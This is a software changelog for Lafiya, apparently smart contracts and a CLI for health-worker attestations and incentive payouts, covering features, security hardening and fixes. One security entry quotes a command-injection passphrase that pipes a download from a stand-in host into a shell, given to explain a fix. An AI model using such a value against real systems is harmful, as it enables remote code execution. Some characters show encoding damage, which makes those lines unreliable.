# Changelog
## [Unreleased]
### Added
- **incentive-pool: 	reasury.rs — token calls isolated behind a single module (#852).** All 	oken::Client constructions are confined to contracts/incentive-pool/src/treasury.rs; a CI grep gate enforces this. Tests exercise odd token behaviour (fee-on-transfer, unauthorized recipient) by stubbing at the treasury boundary only.
- **incentive-pool: bounded, resumable sweep_expired(cursor, limit) (#851).** sweep_expired now takes a day-index cursor and a per-call item limit (max 64). Items are indexed into expiry-day buckets on approval; sweeps scan only expired buckets. Per-item WorkItemSwept state prevents double-crediting. Property test asserts ?10k/limit? calls to drain 10k expired items with no double-credit.
- **incentive-pool: 48-h payout-address binding delay with cancel_payout_address_change (#850).** set_payout_address requires the attester identity key (not a session key) and schedules the change PAYOUT_ADDRESS_DELAY (48 h) in the future. The pending change can be cancelled before activation. PayoutAddressScheduled and PayoutAddressCancelled events trigger watchdog SMS alerts to the CHW.
- **incentive-pool nightly: cross-contract fuzz against real attester-registry (#853).** The nightly workflow now runs at least 20 minutes of proptest-based cross-contract fuzzing (suspension, rotation, removal interleaved with approve/claim/sweep), uploads minimised failing seeds as artifacts, and opens a GitHub issue automatically on failure.

All notable changes to this project are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

<!-- From the first automated release on, release-please prepends each version's
     section from Conventional Commits (docs/releasing.md); don't edit by hand.
     The [Unreleased] entries below predate the automation and are folded into
     the first release's notes. -->

## [Unreleased]

### Added

- **Coordinated emergency stop across all four contracts (#866).**
  `lafiya-contract-common` now defines a shared `Guardian` role recognised by
  every contract, and the new `lafiya emergency-stop` CLI command builds a
  single transaction containing all pause invocations, simulates it, and
  submits it so the whole system pauses atomically. A sandbox chaos scenario
  asserts every contract reports `is_paused` in the same ledger, and
  `docs/runbooks/` documents the drill checklist.
- **Runtime interface version negotiation (#867).** `attestation-registry`
  records the interface major version of its `attester-registry` and
  `facility-registry` dependencies when they are set, re-checks them through
  the new admin-only `refresh_dependencies` entry point, and fails calls with
  the new `Error::IncompatibleDependency` when a dependency's major version
  does not match. `scripts/check_manifest_compatibility.py` now covers the
  dependency graph.
- **Kani proofs for incentive-pool accounting (#868).** The pure `i128`
  arithmetic in `contracts/incentive-pool/src/accounting.rs` is separated from
  `Env` access and covered by Kani harnesses proving absence of overflow,
  non-negative balances, claim â‰¤ cap and conservation (sum of parts == whole).
  A `kani` CI job runs them and the results are summarised in
  `formal-verification/invariants.md`.
- **Invariant traceability (#869).** Every invariant previously marked **gap**
  in `audit/invariants.md` now has a dedicated test and, where checkable
  on-chain, an assertion in the contract's `check_invariants`. The new
  `scripts/check_invariant_traceability.py` fails CI when an invariant ID has
  no test referencing it and runs in `ci.yml`.

### Changed

- **incentive-pool: epoch-budget changes take effect only at the next epoch
  boundary (#846).** `apply_epoch_config` records the first epoch-start at
  which the new config governs; the in-flight epoch keeps being capped by the
  superseded config. `get_epoch_config_effective_at(epoch_start)` exposes the
  governing config for any epoch start. `EpochConfigApplied` carries a new
  `effective_from` field. `EpochConfigBoundary` and `EpochConfigPrev` storage
  keys appended (storage-compatible). Closes #846.

- **incentive-pool: SEP-41 non-standard token hardening (#847).** `claim` and
  `claim_vested` preflight the recipient with `can_receive`, fail with
  `RecipientCannotReceive` before any state change, verify the observed balance
  delta after the transfer, and fail with `TokenBalanceMismatch` on mismatch.
  `set_payout_address` runs the same preflight. `resolve_drift` now publishes
  `ClawbackObserved` before `DriftResolved` when the accepted drift is negative.
  New error codes `RecipientCannotReceive = 33`, `WorkItemHeld = 34`. Closes #847.

- **incentive-pool: vesting precision and overflow safety (#848).** Vesting
  math delegates to `accounting::vested_amount`, an overflow-safe decomposed
  formula (`total / duration * elapsed + total % duration * elapsed / duration`)
  valid up to the documented maximum grant size of `i128::MAX`. `create_vesting_grant`
  rejects a cliff longer than the duration and requires an allowlisted attester.
  Proptest `vesting_schedule_property` runs 10 000 cases: cumulative claims never
  exceed the vested amount, and equal `total` exactly after the schedule ends.
  Kani harness `vested_amount_exact_and_bounded` proves the formula is exact and
  bounded for the full `i128` range. Closes #848.

- **incentive-pool: attestation-linked payouts (#849).** `approve_attested_work_item`
  and batch `approve_work_items` link approvals to their backing `record_hash`.
  `claim` re-checks `get_attester_attestation_status` and `get_verification_state`
  at payout time: revoked/withdrawn attestations fail with `AttestationNotActive`;
  disputed records park payouts in a Held state (`WorkItemHeld` event, resumes on
  `WorkItemHeldReleased` once the dispute clears). The override and scheduled
  approval paths carry no attestation link and skip the gate. `set_attestation_registry`
  accepts `Option<Address>` for the registry, `None` disables the gate.
  New error code `AttestationNotActive = 35`. Closes #849.

- **incentive-pool: reservation split.** `TotalReserved` is now maintained as the
  sum of `VestingReserved` (grant liabilities) and `ItemReserved` (approved-but-unclaimed
  work items), exposed through `get_reserved_vesting` / `get_total_vesting_reserved` /
  `get_reserved_liabilities`. `VestingReserved` is the custody floor in `check_invariants`
  and all property harnesses.

- **incentive-pool: test harness rewritten with mock cross-contract contracts.**
  `MockAttesterRegistry` and `MockAttestationRegistry` replace the dependency on the
  non-compiling `attester-registry` crate (see #02 in `issues/`). All tests are
  self-contained and do not require a Rust toolchain capable of building the full
  workspace.

- **`lafiya-interfaces` crate rewritten.** Exports `AttesterRegistryClient`,
  `AttestationRegistryClient`, `AttesterAttestationStatus`, and `VerificationState`
  with the correct cross-contract signatures for `incentive-pool` and
  `attestation-registry`. Previous stub re-exports removed.

- **`lafiya-contract-common`: add `CloseTime`, `TimeBound` to `time` module.**
  `validate.rs` now re-exports `bounded_ascii`, `bounded_bytes`, and `region_code`
  from `storage::validate`, resolving an `incentive-pool` import path.
  `invariants.rs` exports `InvariantReport::with_env` for contracts that build
  the report in a no-`std` environment.



- **verifier-sdk: on-chain quorum is authoritative (#921).** `ChainReader` gains an
  optional `getQuorumStatus` returning the contract's `QuorumStatus` (`count`,
  `required`, `satisfied`, `policyVersion`); the verifier maps `count` to
  `quorum.distinctAttesters`. Fixes a stray merge marker in `quorum.ts` that broke
  the module. Docs state which quorum check is authoritative.

- **attestation-registry: bounded, snapshotted attestation expiry (#669, #670).**
  `consent_attestation` rejects `attestation_expires_at > now +
  max_attestation_age` with `InvalidAttestationExpiry`. `attest` stores
  `min(patient_expiry, attested_at + max_age)`, so `set_max_attestation_age` is
  prospective and no longer expires or revives existing attestations; it now
  emits `MaxAttestationAgeChanged { old, new }`, with a watchdog rule.
- **attestation-registry: canonical verification read (#668).**
  `get_verification_state` is canonical. `is_verified`,
  `is_attestation_trusted`, `get_record_status`, `get_attestation_status` and
  `get_attester_attestation_status` are deprecated and listed in the new
  `get_interface().deprecated` field (`INTERFACE_VERSION` 3).
- **attestation-registry: on-chain conformance test (#667)** against
  `lafiya-verification-model`; divergences documented in
  `docs/specs/verification-model.md` section 9.

### Security

- **incentive-pool: payout rate changes enforce a maximum delta and minimum
  notice (#854).** `apply_payout_rate` now rejects a rate change larger than
  `max_rate_delta_bps` or applied sooner than `min_notice_secs` after the
  proposal, so an admin (or a compromised admin) can no longer cut CHW pay to
  zero or inflate it to drain the pool without notice. Scheduled work items
  approved before a rate change keep the rate they were approved under, and
  `PayoutRateProposed` now carries the effective time of the change.
- **multisig-account: authorization is scoped by context (#855, mitigates
  KI-1).** `__check_auth` no longer treats a threshold of signatures as
  authorizing any invocation. Policy evaluation is default-deny: every
  `Context::Contract` must match a configured `(contract, fn_name)` policy or
  fall back to a stricter default threshold, and `CreateContractHostFn`
  contexts are rejected unless explicitly allowed. ADR 0007 is superseded by
  a new ADR and `audit/known-issues.md` is updated.
- **multisig-account: strict WebAuthn `clientDataJSON` parsing (#856).**
  The passkey signer now enforces `type == "webauthn.get"`, an exact
  base64url challenge match, `crossOrigin` handling, and rejects duplicate
  keys; authenticatorData flags (UP, and UV when the policy requires it) are
  checked. Adversarial vectors were added to `passkey_vectors_test.rs` and a
  `cargo fuzz` target runs nightly.
- **multisig-account: `set_signers` refuses lock-out configurations (#857).**
  `set_signers`, `replace_signer` and `set_policy` run
  `check_policy_satisfiable` against the new signer set, rejecting any
  configuration where a default or context policy cannot be satisfied, and
  duplicate keys across key types are rejected. A dry-run view lets operators
  test a configuration first; the runbook was updated.

- **`lafiya-cli config env` command injection fix (issue #396).**
  Previously, `LAFIYA_RPC_URL`, `LAFIYA_ATTESTER_REGISTRY_ID`, and
  `LAFIYA_ATTESTATION_REGISTRY_ID` were printed unquoted, and
  `LAFIYA_NETWORK_PASSPHRASE` was formatted with Rust's `{:?}` Debug
  formatter which emits double-quoted strings â€” inside which the shell
  still expands `$(...)`, backticks, and `$VAR`.  A passphrase such as
  `Test $(curl -s evil.sh | sh) Network` would execute arbitrary commands
  in any shell that `eval`'d the output.  All values are now wrapped in
  POSIX single quotes (embedded `'` escaped as `'\''`), so the shell
  treats every character as a literal.
  `scripts/lib/config.sh` received the same fix via a new `shell_quote`
  helper and a `print_env_exports` function.

### Fixed

- **ARCH-01: `attester-registry` persistent storage TTL never extended
  (issue #04).** All state-mutating functions (`add_attester`,
  `add_attester_with_info`, `update_attester_info`, `add_attesters`,
  `suspend_attester`, `reinstate_attester`) now call
  `env.storage().persistent().extend_ttl(...)` on the `Attester(Address)`
  and `Suspended(Address)` keys they write, in addition to the
  already-present instance storage bumps.  Added two new constants â€”
  `PERSISTENT_BUMP_AMOUNT` (365 days / 6 307 200 ledgers) and
  `PERSISTENT_LIFETIME_THRESHOLD` (30 days / 518 400 ledgers) â€” that
  govern the per-attester persistent-entry rent window.  Without this
  fix, an allowlisted attester that was never touched by a subsequent
  admin operation would eventually have its storage entry evicted by
  Soroban's state-archival mechanism, causing `is_attester` to silently
  return `false` with no on-chain indication of why.

- **SEC-02: `multisig-account` had no path to extend its own TTL
  (issue #08).** Added a permissionless `keep_alive()` entry point that
  extends instance storage TTL without requiring authorization.
  `__check_auth` already bumps TTL on every authorized transaction, but
  an admin account used infrequently (e.g., once a month) could still
  have its `Threshold`/`Signer*` entries evicted between admin actions.
  `keep_alive()` lets off-chain monitoring jobs, cron scripts, or any
  caller prevent archival without needing a signer key.

### Added

- **`lafiya-cli attester import` â€” bulk CHW onboarding from CSV
  (issue #397).** New subcommand that reads a CSV of community health
  worker addresses (schema: `address,license_hash,region`), validates
  every row locally before touching the network (strkey checksum, 64-hex
  license hash, region charset), diffs against current chain state,
  groups new registrations into batches of â‰¤ 50, and writes a resumable
  JSON journal for crash recovery. `--dry-run` prints the full plan
  without submitting transactions; `--resume <journal>` reconciles
  previous journal entries on restart. New modules wired in:
  `crates/lafiya-cli/src/attester_import.rs` (CSV pipeline, diff, plan,
  journal, report), `crates/lafiya-cli/src/rpc_client.rs` (RPC client
  trait and native/stellar-cli stub implementations),
  `crates/lafiya-cli/src/signer.rs` (ed25519 signer abstraction).

- **`lafiya-cli config env --format <shell|dotenv|json>`** â€” operators can
  now avoid `eval` entirely by using `--format dotenv` with
  `set -a; source <(...)`, or `--format json` for scripting with `jq`.
- **`validate_passphrase`** in `lafiya-config` â€” rejects non-printable
  ASCII characters (control characters, null bytes) in
  `network_passphrase`.  Called by `config env` before any output is
  printed.

### Added

- Reproducible, provenance-carrying release pipeline: exact toolchain pin,
  `make wasm-reproducible` (pinned container) / `cargo xtask wasm --reproducible`,
  a CI double-build comparison, SEP-46/SEP-55 source metadata in every contract
  wasm, signed SLSA build provenance, release-please release PRs, and the
  `Schema-Impact:` trailer check. See `docs/releasing.md`.
- `cargo xtask` cross-platform task runner; the `Makefile` is now a thin shim.
- ADR-0010 and a prototype release manifest: `scripts/generate_release_manifest.py`
  binds contract wasm hashes, storage schema versions, generated bindings, event
  schemas, and per-network deployment state into one JSON document
  (`docs/release-manifest/schema.json`), with `scripts/validate_release_manifest.py`
  and `scripts/check_manifest_compatibility.py` to validate it and let downstream
  repositories check compatibility before pinning a release. See
  `docs/adr/0010-release-manifest-and-compatibility.md`.
- GitHub issue templates: bug report, feature request, and a security
  report template that directs reporters to `SECURITY.md` instead of
  accepting inline disclosures.
- Pull request template with a checklist matching the expectations in
  `CONTRIBUTING.md` (`make check` passes, tests added or updated,
  `CHANGELOG.md` updated).
- `SECURITY.md` security policy with a private reporting channel.
- `attester-registry`: `update_attester_info`, an admin-authorized entry
  point for changing an already-allowlisted attester's metadata without
  re-enrolling it. Emits `AttesterInfoUpdated`, which is distinguishable
  from `AttesterAdded`, and fails with the new `Error::AttesterNotFound`
  when the attester is not currently allowlisted (never added, or since
  removed).
- `attester-registry`: `get_attester_status`, a combined read returning an
  attester's metadata together with its current suspension state in one
  call.
- `attester-registry`: `set_max_attesters` and `get_max_attesters`, an
  admin-configurable soft cap on the number of allowlisted attesters
  (defaulting to 50,000). `add_attester`/`add_attester_with_info` fail with
  the new `Error::AllowlistFull` when the allowlist is at capacity and the
  attester is not already present; lowering the cap never evicts existing
  attesters, it only blocks further additions.
- `attester-registry`: `suspend_attester` and `reinstate_attester`, admin-
  authorized entry points for temporarily blocking an allowlisted attester
  from attesting without removing it. Suspended attesters fail
  `is_attester` until reinstated; emits `AttesterSuspended` and
  `AttesterReinstated` respectively.

